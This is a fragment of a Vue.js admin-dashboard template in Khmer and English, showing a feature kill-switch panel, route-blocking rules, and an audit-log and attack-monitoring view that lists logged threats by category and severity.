                <div class="card p-4 border-amber-500/30 bg-amber-500/5 dark:bg-amber-950/20">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-amber-600 dark:text-amber-400">Root Bypass</span>
                        <span class="icon-chip bg-amber-100 text-amber-700 dark:bg-amber-500/20 dark:text-amber-300">
                            <ShieldCheck class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-base font-bold text-amber-700 dark:text-amber-300">Super Admin Active</p>
                    <p class="mt-0.5 text-[11px] text-slate-500 dark:text-slate-400">Developer retains bypass access</p>
                </div>
            </div>

            <!-- Core System Functions Grid -->
            <div class="card p-5">
                <div class="mb-5 flex flex-wrap items-center justify-between gap-3 border-b border-slate-100 pb-4 dark:border-white/5">
                    <div>
                        <h3 class="text-base font-bold text-slate-900 dark:text-white flex items-center gap-2">
                            <Sliders class="h-5 w-5 text-brand-500" />
                            ប្រព័ន្ធបិទ/បើក Function ប្រចាំការ (Core System Functions)
                        </h3>
                        <p class="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
                            ចុច Switch ដើម្បីបិទភ្លាមៗ (Kill-Switch) ទៅកាន់គ្រប់ User ទាំងអស់។ Super Admin នៅតែអាច Access បានដើម្បី Test និង Debug។
                        </p>
                    </div>
                    <button
                        type="button"
                        class="btn btn-secondary btn-sm"
                        :disabled="featuresLoading"
                        @click="fetchFeatures"
                    >
                        <RefreshCw class="h-3.5 w-3.5" :class="{ 'animate-spin': featuresLoading }" />
                        Refresh Status
                    </button>
                </div>

                <div v-if="featuresLoading" class="py-12 text-center text-xs text-slate-400">
                    <RefreshCw class="mx-auto h-6 w-6 animate-spin text-brand-500 mb-2" />
                    កំពុងទាញយកទិន្នន័យប្រព័ន្ធ Feature...
                </div>

                <div v-else class="grid gap-4 md:grid-cols-2">
                    <div
                        v-for="feat in featuresList"
                        :key="feat.key"
                        class="relative rounded-2xl border p-4.5 transition-all"
                        :class="feat.enabled 
                            ? 'border-slate-200 bg-white hover:border-slate-300 dark:border-white/10 dark:bg-surface-dark' 
                            : 'border-rose-300/80 bg-rose-500/5 hover:border-rose-400 dark:border-rose-500/30 dark:bg-rose-950/20'"
                    >
                        <div class="flex items-start justify-between gap-3">
                            <div class="flex items-start gap-3">
                                <div
                                    class="flex h-11 w-11 shrink-0 items-center justify-center rounded-xl text-white shadow-sm"
                                    :class="feat.enabled ? 'bg-gradient-to-br from-brand-600 to-indigo-600' : 'bg-gradient-to-br from-rose-600 to-amber-600'"
                                >
                                    <component :is="getFeatureIcon(feat.key)" class="h-5 w-5" />
                                </div>
                                <div class="space-y-1">
                                    <div class="flex items-center gap-2">
                                        <h4 class="text-sm font-bold text-slate-900 dark:text-white">{{ feat.name }}</h4>
                                        <button
                                            type="button"
                                            class="badge text-[10px] font-bold cursor-pointer transition hover:opacity-80"
                                            :class="feat.enabled ? 'badge-emerald' : 'badge-rose'"
                                            :disabled="feat.saving"
                                            :title="feat.enabled ? 'Click to disable' : 'Click to enable'"
                                            @click="toggleFeature(feat)"
                                        >
                                            {{ feat.enabled ? 'ONLINE' : 'KILLED' }}
                                        </button>
                                    </div>
                                    <p class="text-xs text-slate-500 dark:text-slate-400 leading-relaxed">
                                        {{ feat.description }}
                                    </p>
                                </div>
                            </div>

                            <!-- Real-time Toggle Switch -->
                            <div class="flex flex-col items-end gap-1 shrink-0">
                                <button
                                    type="button"
                                    role="switch"
                                    :aria-checked="feat.enabled"
                                    :title="feat.enabled ? 'Click to disable function' : 'Click to enable function'"
                                    class="relative inline-flex h-6 w-11 shrink-0 cursor-pointer rounded-full border-2 border-transparent transition-colors duration-200 ease-in-out focus:outline-none focus:ring-2 focus:ring-brand-500 focus:ring-offset-2"
                                    :class="feat.enabled ? 'bg-emerald-500' : 'bg-slate-300 dark:bg-slate-700'"
                                    :disabled="feat.saving"
                                    @click="toggleFeature(feat)"
                                >
                                    <span
                                        aria-hidden="true"
                                        class="pointer-events-none inline-block h-5 w-5 transform rounded-full bg-white shadow-lg ring-0 transition duration-200 ease-in-out"
                                        :class="feat.enabled ? 'translate-x-5' : 'translate-x-0'"
                                    />
                                </button>
                                <span class="text-[10px] font-semibold tracking-wider uppercase select-none" :class="feat.enabled ? 'text-emerald-600 dark:text-emerald-400' : 'text-slate-400 dark:text-slate-500'">
                                    {{ feat.enabled ? 'Enabled' : 'Disabled' }}
                                </span>
                            </div>
                        </div>

                        <!-- Disabled Reason Message Display -->
                        <div v-if="!feat.enabled" class="mt-3 rounded-xl border border-rose-200 bg-rose-50/70 p-2.5 text-xs text-rose-900 dark:border-rose-900/50 dark:bg-rose-950/40 dark:text-rose-200">
                            <p class="font-bold flex items-center gap-1.5 text-rose-700 dark:text-rose-300">
                                <AlertTriangle class="h-3.5 w-3.5" />
                                សារជូនដំណឹងទៅកាន់ User ពេលព្យាយាមចូលប្រើ៖
                            </p>
                            <p class="mt-1 italic font-medium text-rose-800 dark:text-rose-200">
                                "{{ feat.disabled_message }}"
                            </p>
                        </div>

                        <!-- Protected Route Patterns Badges -->
                        <div class="mt-3.5 pt-3 border-t border-slate-100 dark:border-white/5 flex items-center justify-between text-xs">
                            <div class="flex items-center gap-1.5 flex-wrap">
                                <span class="text-[11px] font-medium text-slate-400">Protected Routes:</span>
                                <code
                                    v-for="(pattern, pidx) in (feat.routes || []).slice(0, 2)"
                                    :key="pidx"
                                    class="rounded bg-slate-100 px-1.5 py-0.5 font-mono text-[10px] text-slate-700 dark:bg-white/10 dark:text-slate-300"
                                >
                                    {{ pattern }}
                                </code>
                                <span v-if="(feat.routes || []).length > 2" class="text-[10px] text-slate-400">
                                    +{{ feat.routes.length - 2 }} more
                                </span>
                            </div>

                            <button
                                type="button"
                                class="btn btn-ghost btn-xs text-brand-600 hover:text-brand-500 font-semibold"
                                @click="openEditFeatureModal(feat)"
                            >
                                <Pencil class="h-3 w-3 mr-1" />
                                Edit Message
                            </button>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Custom Route Kill-Switch Rules -->
            <div class="card p-5">
                <div class="mb-4 flex flex-wrap items-center justify-between gap-3 border-b border-slate-100 pb-4 dark:border-white/5">
                    <div>
                        <h3 class="text-base font-bold text-slate-900 dark:text-white flex items-center gap-2">
                            <Ban class="h-5 w-5 text-rose-500" />
                            Custom Route Kill-Switch Rules
                        </h3>
                        <p class="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
                            កំណត់បិទ URL Pattern ឬ Route ជាក់លាក់ណាមួយដោយសេរី (ឧទាហរណ៍៖ <code class="font-mono text-rose-600">api/rooms/*/book</code>, <code class="font-mono text-rose-600">api/export/*</code>)
                        </p>
                    </div>
                    <button
                        type="button"
                        class="btn btn-primary btn-sm bg-gradient-to-r from-rose-600 to-brand-600 hover:from-rose-500 hover:to-brand-500 border-none text-white shadow-sm"
                        @click="openAddRuleModal"
                    >
                        <PlusCircle class="h-4 w-4" />
                        បន្ថែម Route Rule ថ្មី
                    </button>
                </div>

                <div v-if="customRulesList.length === 0" class="py-8 text-center text-xs text-slate-400">
                    <p>មិនទាន់មាន Custom Route Kill-Switch Rule នៅឡើយទេ។ ចុចប៊ូតុងខាងលើដើម្បីបន្ថែម។</p>
                </div>

                <div v-else class="overflow-x-auto rounded-xl border border-slate-200/80 dark:border-white/10">
                    <table class="table table-compact">
                        <thead>
                            <tr>
                                <th>Rule Name</th>
                                <th>Route Pattern</th>
                                <th>HTTP Method</th>
                                <th>Blocked Message</th>
                                <th class="text-center">Status</th>
                                <th class="text-right">Actions</th>
                            </tr>
                        </thead>
                        <tbody>
                            <tr v-for="rule in customRulesList" :key="rule.id">
                                <td class="font-bold text-slate-900 dark:text-white">
                                    {{ rule.name }}
                                </td>
                                <td>
                                    <code class="rounded bg-rose-50 px-2 py-0.5 font-mono text-[11px] text-rose-600 font-bold dark:bg-rose-950/40 dark:text-rose-300">
                                        {{ rule.pattern }}
                                    </code>
                                </td>
                                <td>
                                    <span class="rounded bg-slate-100 px-1.5 py-0.5 font-mono text-[10px] text-slate-700 dark:bg-white/10 dark:text-slate-300 uppercase font-semibold">
                                        {{ (rule.methods || ['*']).join(', ') }}
                                    </span>
                                </td>
                                <td class="text-slate-600 dark:text-slate-300 max-w-xs truncate" :title="rule.disabled_message">
                                    {{ rule.disabled_message || '—' }}
                                </td>
                                <td class="text-center">
                                    <button
                                        type="button"
                                        class="inline-flex items-center gap-1.5 px-2.5 py-1 rounded-full text-[11px] font-bold transition"
                                        :class="(rule.enabled ?? true) ? 'bg-rose-50 text-rose-700 hover:bg-rose-100 dark:bg-rose-950/40 dark:text-rose-300' : 'bg-slate-100 text-slate-600 hover:bg-slate-200 dark:bg-white/10 dark:text-slate-300'"
                                        @click="toggleCustomRule(rule)"
                                    >
                                        <span class="h-1.5 w-1.5 rounded-full" :class="(rule.enabled ?? true) ? 'bg-rose-500' : 'bg-slate-400'" />
                                        {{ (rule.enabled ?? true) ? '🛑 Blocked (Active)' : '⚪ Inactive (Allowed)' }}
                                    </button>
                                </td>
                                <td class="py-3 text-right">
                                    <button
                                        type="button"
                                        class="btn btn-ghost btn-xs text-rose-600 hover:text-rose-500"
                                        @click="deleteCustomRule(rule)"
                                    >
                                        <Trash2 class="h-3.5 w-3.5" />
                                        Remove
                                    </button>
                                </td>
                            </tr>
                        </tbody>
                    </table>
                </div>
            </div>
        </div>

        <!-- ───────────────────────────────────────────────────────────────────
             TAB 5: AUDIT LOGS & CYBER ATTACK INTELLIGENCE
        ─────────────────────────────────────────────────────────────────── -->
        <div v-if="activeTab === 'audit'" class="space-y-6">
            <!-- Hero Security Overview Card -->
            <div class="rounded-3xl border border-rose-500/30 bg-gradient-to-br from-rose-950/20 via-slate-900/40 to-slate-950/70 p-5.5 backdrop-blur-md shadow-xl dark:border-rose-500/25">
                <div class="flex flex-wrap items-center justify-between gap-4">
                    <div class="flex items-start gap-3.5">
                        <span class="flex h-12 w-12 shrink-0 items-center justify-center rounded-2xl bg-gradient-to-br from-rose-600 to-amber-600 text-white shadow-lg shadow-rose-600/30">
                            <ShieldAlert class="h-6 w-6" />
                        </span>
                        <div>
                            <div class="flex items-center gap-2.5 flex-wrap">
                                <h3 class="text-base sm:text-lg font-black text-slate-900 dark:text-white">
                                    ប្រព័ន្ធសវនកម្ម & តាមដានការវាយប្រហារ (Audit & Cyber Threat Intelligence)
                                </h3>
                                <span class="badge badge-rose text-[10px] font-bold tracking-wider uppercase animate-pulse">
                                    Shield Active
                                </span>
                                <span class="rounded-full bg-emerald-500/10 text-emerald-600 px-2.5 py-0.5 text-[11px] font-bold border border-emerald-500/30 dark:text-emerald-400">
                                    🛡️ 100% Defense Rate
                                </span>
                            </div>
                            <p class="mt-1 text-xs text-slate-500 dark:text-slate-300 max-w-2xl leading-relaxed">
                                តាមដានរាល់សកម្មភាព Audit Logs របស់ <strong class="text-slate-900 dark:text-white">Student, Leader, Admin</strong> និងការវិភាគស៊ីជម្រៅពីរបៀបវាយប្រហារផ្សេងៗ (SQL Injection, XSS, Path Traversal, Brute Force, Malicious Scanners) ជាមួយការបកស្រាយរបៀបវាយប្រហារ និងវិធានការការពារ។
                            </p>
                        </div>
                    </div>

                    <div class="flex items-center gap-2 flex-wrap">
                        <button
                            type="button"
                            class="btn btn-sm bg-gradient-to-r from-amber-600 to-rose-600 hover:from-amber-500 hover:to-rose-500 text-white border-none shadow-md shadow-amber-600/20 font-bold"
                            @click="openSimulateModal"
                        >
                            <Play class="h-3.5 w-3.5 fill-current" />
                            សាកល្បងវាយប្រហារ (Simulate Attack)
                        </button>
                        <button
                            type="button"
                            class="btn btn-secondary btn-sm"
                            @click="showClearLogsModal = true"
                        >
                            <Trash2 class="h-3.5 w-3.5" />
                            Clear Logs
                        </button>
                        <button
                            type="button"
                            class="btn btn-secondary btn-sm"
                            :disabled="auditLoading"
                            @click="fetchAuditData"
                        >
                            <RefreshCw class="h-3.5 w-3.5" :class="{ 'animate-spin': auditLoading }" />
                            Refresh
                        </button>
                    </div>
                </div>
            </div>

            <!-- Metric Stat Cards -->
            <div class="grid gap-4 sm:grid-cols-2 lg:grid-cols-4">
                <div class="card p-4">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-slate-500 dark:text-slate-400">Total Audit Events</span>
                        <span class="icon-chip bg-slate-100 text-slate-600 dark:bg-white/10 dark:text-slate-300">
                            <Activity class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-2xl font-black text-slate-900 dark:text-white">{{ auditStats.total_events || 0 }}</p>
                    <p class="mt-0.5 text-[11px] text-slate-400">Chronological operations logged</p>
                </div>

                <div class="card p-4 border-rose-500/30 bg-rose-500/5 dark:bg-rose-950/20">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-rose-600 dark:text-rose-400">Detected Cyber Attacks</span>
                        <span class="icon-chip bg-rose-100 text-rose-700 dark:bg-rose-500/20 dark:text-rose-300">
                            <Flame class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-2xl font-black text-rose-600 dark:text-rose-400">{{ auditStats.total_attacks || 0 }}</p>
                    <p class="mt-0.5 text-[11px] text-slate-500 dark:text-slate-400">Exploits identified & intercepted</p>
                </div>

                <div class="card p-4 border-emerald-500/30 bg-emerald-500/5 dark:bg-emerald-950/20">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-emerald-600 dark:text-emerald-400">Threats Blocked</span>
                        <span class="icon-chip bg-emerald-100 text-emerald-700 dark:bg-emerald-500/20 dark:text-emerald-300">
                            <CheckCircle2 class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-2xl font-black text-emerald-600 dark:text-emerald-400">{{ auditStats.blocked_attacks || 0 }}</p>
                    <p class="mt-0.5 text-[11px] text-slate-500 dark:text-slate-400">100% neutralized with HTTP 403</p>
                </div>

                <div class="card p-4">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-slate-500 dark:text-slate-400">Role Activity Breakdown</span>
                        <span class="icon-chip bg-slate-100 text-slate-600 dark:bg-white/10 dark:text-slate-300">
                            <Users class="h-4 w-4" />
                        </span>
                    </div>
                    <div class="mt-2 flex items-center gap-1.5 flex-wrap">
                        <span class="rounded bg-sky-100 px-1.5 py-0.5 font-mono text-[10px] font-bold text-sky-700 dark:bg-sky-950/40 dark:text-sky-300">
                            Student: {{ auditStats.roles?.student || 0 }}
                        </span>
                        <span class="rounded bg-indigo-100 px-1.5 py-0.5 font-mono text-[10px] font-bold text-indigo-700 dark:bg-indigo-950/40 dark:text-indigo-300">
                            Leader: {{ auditStats.roles?.leader || 0 }}
                        </span>
                        <span class="rounded bg-violet-100 px-1.5 py-0.5 font-mono text-[10px] font-bold text-violet-700 dark:bg-violet-950/40 dark:text-violet-300">
                            Admin: {{ auditStats.roles?.admin || 0 }}
                        </span>
                        <span class="rounded bg-rose-100 px-1.5 py-0.5 font-mono text-[10px] font-bold text-rose-700 dark:bg-rose-950/40 dark:text-rose-300">
                            Super: {{ auditStats.roles?.super_admin || 0 }}
                        </span>
                    </div>
                    <p class="mt-1 text-[11px] text-slate-400">Total verified actors</p>
                </div>
            </div>

            <!-- Stream Switcher & Filters Card -->
            <div class="card p-5">
                <div class="flex flex-wrap items-center justify-between gap-4 border-b border-slate-100 pb-4 dark:border-white/5">
                    <!-- Stream Toggle Tabs -->
                    <div class="flex items-center rounded-xl bg-slate-100 p-1 dark:bg-white/5">
                        <button
                            type="button"
                            class="flex items-center gap-2 rounded-lg px-3.5 py-1.5 text-xs font-bold transition"
                            :class="auditStream === 'threats' ? 'bg-rose-600 text-white shadow-sm' : 'text-slate-500 hover:text-slate-900 dark:text-slate-400 dark:hover:text-white'"
                            @click="auditStream = 'threats'; auditPagination.current_page = 1; fetchAuditLogs()"
                        >
                            <ShieldAlert class="h-4 w-4" />
                            Security Threats & Attacks (ការវាយប្រហារ & ការវិភាគ)
                            <span class="rounded-full bg-white/20 px-1.5 py-0.2 text-[10px]">
                                {{ auditStats.total_attacks || 0 }}
                            </span>
                        </button>
                        <button
                            type="button"
                            class="flex items-center gap-2 rounded-lg px-3.5 py-1.5 text-xs font-bold transition"
                            :class="auditStream === 'all' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500 hover:text-slate-900 dark:text-slate-400 dark:hover:text-white'"
                            @click="auditStream = 'all'; auditPagination.current_page = 1; fetchAuditLogs()"
                        >
                            <Activity class="h-4 w-4" />
                            All Operations Audit Trail (សវនកម្មទូទៅគ្រប់ Role)
                            <span class="rounded-full bg-slate-200/80 px-1.5 py-0.2 text-[10px] dark:bg-white/10">
                                {{ auditStats.total_events || 0 }}
                            </span>
                        </button>
                    </div>

                    <!-- Search Input -->
                    <div class="relative w-full sm:w-64">
                        <Search class="pointer-events-none absolute left-3 top-1/2 h-3.5 w-3.5 -translate-y-1/2 text-slate-400" />
                        <input
                            v-model="auditSearch"
                            type="text"
                            class="input pl-8 py-1.5 text-xs"
                            placeholder="ស្វែងរក IP, User, Payload..."
                            @input="debouncedFetchAuditLogs"
                        />
                    </div>
                </div>

                <!-- Filters Strip -->
                <div class="mt-4 flex flex-wrap items-center gap-3">
                    <!-- Role Filter -->
                    <div class="flex items-center gap-1.5 text-xs">
                        <span class="font-semibold text-slate-500 dark:text-slate-400">Role:</span>
                        <AppSelect
                            v-model="auditRoleFilter"
                            class="input py-1 text-xs w-auto"
                            @change="auditPagination.current_page = 1; fetchAuditLogs()"
                        >
                            <option value="all">All Roles</option>
                            <option value="student">Student (សិស្ស)</option>
                            <option value="leader">Leader (ប្រធានជាន់)</option>
                            <option value="admin">Admin (អ្នកគ្រប់គ្រង)</option>
                            <option value="super_admin">Super Admin (អ្នកអភិវឌ្ឍន៍)</option>
                            <option value="guest">Guest / Attacker</option>
                        </AppSelect>
                    </div>

                    <!-- Attack Type Filter (when in threats stream) -->
                    <div v-if="auditStream === 'threats'" class="flex items-center gap-1.5 text-xs">
                        <span class="font-semibold text-slate-500 dark:text-slate-400">Attack Type:</span>
                        <AppSelect
                            v-model="auditAttackTypeFilter"
                            class="input py-1 text-xs w-auto font-mono text-[11px]"
                            @change="auditPagination.current_page = 1; fetchAuditLogs()"
                        >
                            <option value="all">All Attack Types</option>
                            <option value="SQL_INJECTION">SQL Injection (SQLi)</option>
                            <option value="XSS">Cross-Site Scripting (XSS)</option>
                            <option value="PATH_TRAVERSAL">Path Traversal / LFI</option>
                            <option value="BRUTE_FORCE">Brute Force / Credential Stuffing</option>
                            <option value="MALICIOUS_SCANNER">Malicious Vulnerability Scanner</option>
                            <option value="UNAUTHORIZED_ACCESS">Privilege Escalation / IDOR</option>
                        </AppSelect>
                    </div>

                    <!-- Category Filter (when in all operations stream) -->
                    <div v-if="auditStream === 'all'" class="flex items-center gap-1.5 text-xs">
                        <span class="font-semibold text-slate-500 dark:text-slate-400">Category:</span>
                        <AppSelect
                            v-model="auditCategoryFilter"
                            class="input py-1 text-xs w-auto"
                            @change="auditPagination.current_page = 1; fetchAuditLogs()"
                        >
                            <option value="all">All Categories</option>
                            <option value="security">Security</option>
                            <option value="auth">Authentication</option>
                            <option value="billing">Billing & Financial</option>
                            <option value="operations">Operations & Rooms</option>
                            <option value="facility">Facility & Maintenance</option>
                            <option value="communication">Communication</option>
                            <option value="system">System & Settings</option>
                        </AppSelect>
                    </div>

                    <!-- Severity Filter -->
                    <div class="flex items-center gap-1.5 text-xs">
                        <span class="font-semibold text-slate-500 dark:text-slate-400">Severity:</span>
                        <AppSelect
                            v-model="auditSeverityFilter"
                            class="input py-1 text-xs w-auto"
                            @change="auditPagination.current_page = 1; fetchAuditLogs()"
                        >
                            <option value="all">All Severities</option>
                            <option value="critical">Critical (គ្រោះថ្នាក់បំផុត)</option>
                            <option value="high">High (ខ្ពស់)</option>
                            <option value="warning">Warning (ការព្រមាន)</option>
                            <option value="info">Info (ទូទៅ)</option>
                        </AppSelect>
                    </div>

                    <!-- Reset Filters Button -->
                    <button
                        v-if="auditRoleFilter !== 'all' || auditCategoryFilter !== 'all' || auditSeverityFilter !== 'all' || auditAttackTypeFilter !== 'all' || auditSearch"
                        type="button"
                        class="btn btn-ghost btn-xs text-rose-600 hover:text-rose-500 ml-auto"
                        @click="auditRoleFilter = 'all'; auditCategoryFilter = 'all'; auditSeverityFilter = 'all'; auditAttackTypeFilter = 'all'; auditSearch = ''; fetchAuditLogs()"
                    >
                        Reset Filters
                    </button>
                </div>
            </div>

            <!-- STREAM 1: CYBER ATTACKS & THREATS VIEW -->
            <div v-if="auditStream === 'threats'" class="space-y-4">
                <div v-if="auditLoading" class="card py-16 text-center text-xs text-slate-400">
                    <RefreshCw class="mx-auto h-7 w-7 animate-spin text-rose-500 mb-2" />
                    កំពុងទាញយកទិន្នន័យ Security Attack Logs...
                </div>

                <div v-else-if="auditLogsList.length === 0" class="card py-16 text-center text-xs text-slate-400">
                    <ShieldCheck class="mx-auto h-10 w-10 text-emerald-500 mb-2" />
                    <p class="text-sm font-bold text-slate-700 dark:text-slate-200">គ្មានការវាយប្រហារត្រូវរកឃើញតាមលក្ខខណ្ឌនេះឡើយ (No Threats Found)</p>
                    <p class="mt-1">ប្រព័ន្ធដំណើរការប្រកបដោយសុវត្ថិភាព 100%</p>
                </div>

                <div v-else class="grid gap-4">
                    <div
                        v-for="threat in auditLogsList"
                        :key="threat.id"
                        class="card relative overflow-hidden border p-5 transition hover:border-rose-400/80 dark:hover:border-rose-500/50"
                        :class="threat.severity === 'critical' ? 'border-rose-500/40 bg-rose-500/[0.03] dark:bg-rose-950/20' : 'border-amber-500/30 bg-amber-500/[0.02] dark:bg-amber-950/15'"
                    >
                        <div class="flex flex-wrap items-start justify-between gap-4">
                            <!-- Left Details -->
                            <div class="space-y-2.5 max-w-3xl">
                                <!-- Badges Row -->
                                <div class="flex items-center gap-2 flex-wrap">
                                    <!-- Attack Type Badge -->
                                    <span
                                        class="rounded-lg px-2.5 py-0.5 font-mono text-[11px] font-black uppercase tracking-wider border shadow-xs"
                                        :class="getAttackBadgeClass(threat.attack_type)"
                                    >
                                        {{ threat.attack_type || 'SECURITY_THREAT' }}
                                    </span>

                                    <!-- Severity Badge -->
                                    <span
                                        class="badge text-[10px] font-extrabold uppercase"
                                        :class="{
                                            'badge-rose animate-pulse': threat.severity === 'critical',
                                            'bg-amber-100 text-amber-800 dark:bg-amber-950/60 dark:text-amber-300': threat.severity === 'high',
                                            'badge-slate': threat.severity === 'medium' || threat.severity === 'info'
                                        }"
                                    >
                                        {{ threat.severity }}
                                    </span>

                                    <!-- Blocked Status Badge -->
                                    <span class="rounded-full bg-emerald-500/15 text-emerald-700 dark:text-emerald-300 px-2.5 py-0.5 text-[10px] font-bold border border-emerald-500/30 flex items-center gap-1">
                                        <ShieldCheck class="h-3 w-3" />
                                        BLOCKED (HTTP {{ threat.status_code || 403 }})
                                    </span>

                                    <!-- Target URL & Method -->
                                    <span class="rounded bg-slate-100 px-2 py-0.5 font-mono text-[11px] text-slate-700 dark:bg-white/10 dark:text-slate-300">
                                        <strong class="text-rose-600 dark:text-rose-400">{{ threat.method }}</strong> {{ threat.url ? (threat.url.replace(/^https?:\/\/[^\/]+/, '')) : '—' }}
                                    </span>
                                </div>

                                <!-- Vector & Payload Monospace Block -->
                                <div class="rounded-xl border border-slate-200/80 bg-slate-900 p-3 font-mono text-xs text-rose-300 shadow-inner dark:border-white/10">
                                    <div class="flex items-center justify-between text-[11px] text-slate-400 pb-1.5 border-b border-slate-800">
                                        <span class="flex items-center gap-1.5">
                                            <Code2 class="h-3.5 w-3.5 text-rose-400" />
                                            Target Vector: <strong class="text-slate-200">{{ threat.attack_vector || 'Incoming Request Parameter' }}</strong>
                                        </span>
                                        <button
                                            type="button"
                                            class="hover:text-white flex items-center gap-1 text-[10px] text-slate-400"
                                            @click="copyToClipboard(threat.attack_payload)"
                                        >
                                            <Copy class="h-3 w-3" />
                                            Copy Payload
                                        </button>
                                    </div>
                                    <div class="mt-2 text-rose-400 font-bold whitespace-pre-wrap break-all leading-relaxed">
                                        {{ threat.attack_payload || threat.description }}
                                    </div>
                                </div>

                                <!-- Khmer Explanation Excerpt -->
                                <div class="rounded-xl bg-slate-50 p-2.5 text-xs text-slate-700 dark:bg-white/5 dark:text-slate-300 flex items-start gap-2">
                                    <Info class="h-4 w-4 shrink-0 text-amber-500 mt-0.5" />
                                    <div>
                                        <strong class="text-slate-900 dark:text-white">របៀបនៃការវាយប្រហារ (Attack Mechanism):</strong>
                                        <p class="mt-0.5 line-clamp-2 text-xs leading-relaxed text-slate-600 dark:text-slate-300">
                                            {{ threat.attack_explanation || threat.description }}
                                        </p>
                                    </div>
                                </div>
                            </div>

                            <!-- Right Metadata & Action Button -->
                            <div class="flex flex-col items-end justify-between gap-3 shrink-0 self-stretch">
                                <div class="text-right text-xs space-y-1">
                                    <span class="rounded bg-slate-100 px-2 py-0.5 text-[11px] font-semibold text-slate-600 dark:bg-white/10 dark:text-slate-300">
                                        {{ timeAgo(threat.created_at) }}
                                    </span>
                                    <div class="font-mono text-[11px] text-slate-500 dark:text-slate-400">
                                        IP: <strong class="text-slate-700 dark:text-slate-200">{{ threat.ip_address || '—' }}</strong>
                                    </div>
                                    <div class="text-[11px] text-slate-400 truncate max-w-[200px]" :title="threat.user_name || threat.user_agent">
                                        {{ threat.user_name || threat.user_agent || 'External Client' }}
                                    </div>
                                </div>

                                <button
                                    type="button"
                                    class="btn btn-primary btn-sm bg-gradient-to-r from-rose-600 to-amber-600 hover:from-rose-500 hover:to-amber-500 text-white border-none shadow-md shadow-rose-500/20 font-bold"
                                    @click="openThreatAnalysis(threat)"
                                >
                                    <Eye class="h-3.5 w-3.5" />
                                    មើលរបៀបវាយប្រហារ (Analyze)
                                </button>
                            </div>
                        </div>
                    </div>
                </div>
            </div>

            <!-- STREAM 2: ALL OPERATIONS AUDIT TRAIL TABLE -->
            <div v-else class="card card-sheen p-0 overflow-hidden shadow-card">
                <div v-if="auditLoading" class="py-16 text-center text-xs text-slate-400">
                    <RefreshCw class="mx-auto h-7 w-7 animate-spin text-brand-500 mb-2" />
                    កំពុងទាញយកកំណត់ត្រាសវនកម្មប្រព័ន្ធ (Audit Trail)...
                </div>

                <div v-else-if="auditLogsList.length === 0" class="py-16 text-center text-xs text-slate-400">
                    <Activity class="mx-auto h-10 w-10 text-slate-400 mb-2" />
                    គ្មានកំណត់ត្រាសវនកម្មតាមលក្ខខណ្ឌស្វែងរកនេះឡើយ។
                </div>

                <div v-else class="scrollbar-thin overflow-x-auto">
                    <table class="table text-xs">
                        <thead>
                            <tr>
                                <th>User & Role</th>
                                <th>Action & Category</th>
                                <th>Description</th>
                                <th>Method & Path</th>
                                <th>IP Address</th>
                                <th>Time</th>
                                <th class="text-center">Status</th>
                                <th class="text-right">Details</th>
                            </tr>
                        </thead>
                        <tbody class="divide-y divide-slate-100 dark:divide-white/5">
                            <tr
                                v-for="log in auditLogsList"
                                :key="log.id"
                                class="transition hover:bg-slate-50/50 dark:hover:bg-white/5"
                                :class="{ 'bg-rose-500/5': log.is_attack }"
                            >
                                <td class="py-3 pl-4 pr-3">
                                    <div class="flex items-center gap-2">
                                        <div class="flex h-7 w-7 shrink-0 items-center justify-center rounded-lg bg-slate-200 text-xs font-bold text-slate-700 dark:bg-white/10 dark:text-slate-200 uppercase">
                                            {{ (log.user_name || 'U').charAt(0) }}
                                        </div>
                                        <div>
                                            <div class="flex items-center gap-1.5">
                                                <span class="font-bold text-slate-900 dark:text-white">{{ log.user_name || 'Anonymous' }}</span>
                                                <span class="badge text-[9px] font-bold uppercase" :class="getRoleBadgeClass(log.role)">
                                                    {{ log.role }}
                                                </span>
                                            </div>
                                            <p class="text-[10px] text-slate-400">{{ log.user_email || '—' }}</p>
                                        </div>
                                    </div>
                                </td>

                                <td class="py-3 px-3">
                                    <div class="space-y-0.5">
                                        <span class="font-mono text-[11px] font-semibold text-slate-800 dark:text-slate-200">
                                            {{ log.action }}
                                        </span>
                                        <div>
                                            <span class="rounded bg-slate-100 px-1.5 py-0.2 text-[9px] font-semibold text-slate-500 dark:bg-white/10 dark:text-slate-400 uppercase">
                                                {{ log.category }}
                                            </span>
                                        </div>
                                    </div>
                                </td>

                                <td class="py-3 px-3 text-slate-700 dark:text-slate-300 max-w-sm truncate" :title="log.description">
                                    {{ log.description }}
                                </td>

                                <td class="py-3 px-3 font-mono text-[10px]">
                                    <span class="font-bold text-brand-600 dark:text-brand-400">{{ log.method }}</span>
                                    <span class="text-slate-500 ml-1">{{ log.url ? (log.url.replace(/^https?:\/\/[^\/]+/, '')) : '—' }}</span>
                                </td>

                                <td class="py-3 px-3 font-mono text-[11px] text-slate-500">
                                    {{ log.ip_address || '—' }}
                                </td>

                                <td class="py-3 px-3 text-[11px] text-slate-500 whitespace-nowrap">
                                    {{ timeAgo(log.created_at) }}
                                </td>

                                <td class="py-3 px-3 text-center whitespace-nowrap">
                                    <span
                                        class="badge text-[10px] font-bold"
                                        :class="log.status === 'blocked' ? 'badge-rose' : log.status === 'success' ? 'badge-emerald' : 'badge-amber'"
                                    >
                                        {{ log.status }}
                                    </span>
                                </td>

                                <td class="py-3 pr-4 pl-3 text-right">
                                    <button
                                        v-if="log.is_attack"
                                        type="button"
                                        class="btn btn-ghost btn-xs text-rose-600 hover:text-rose-500 font-bold"
                                        @click="openThreatAnalysis(log)"
                                    >
                                        <Eye class="h-3 w-3 mr-1" />
                                        Analyze
                                    </button>
                                    <button
                                        v-else
                                        type="button"
                                        class="btn btn-ghost btn-xs text-slate-600 hover:text-slate-900 dark:text-slate-400 dark:hover:text-white"
                                        @click="openLogDetail(log)"
                                    >
                                        Inspect
                                    </button>
                                </td>
                            </tr>
                        </tbody>
                    </table>
                </div>
            </div>

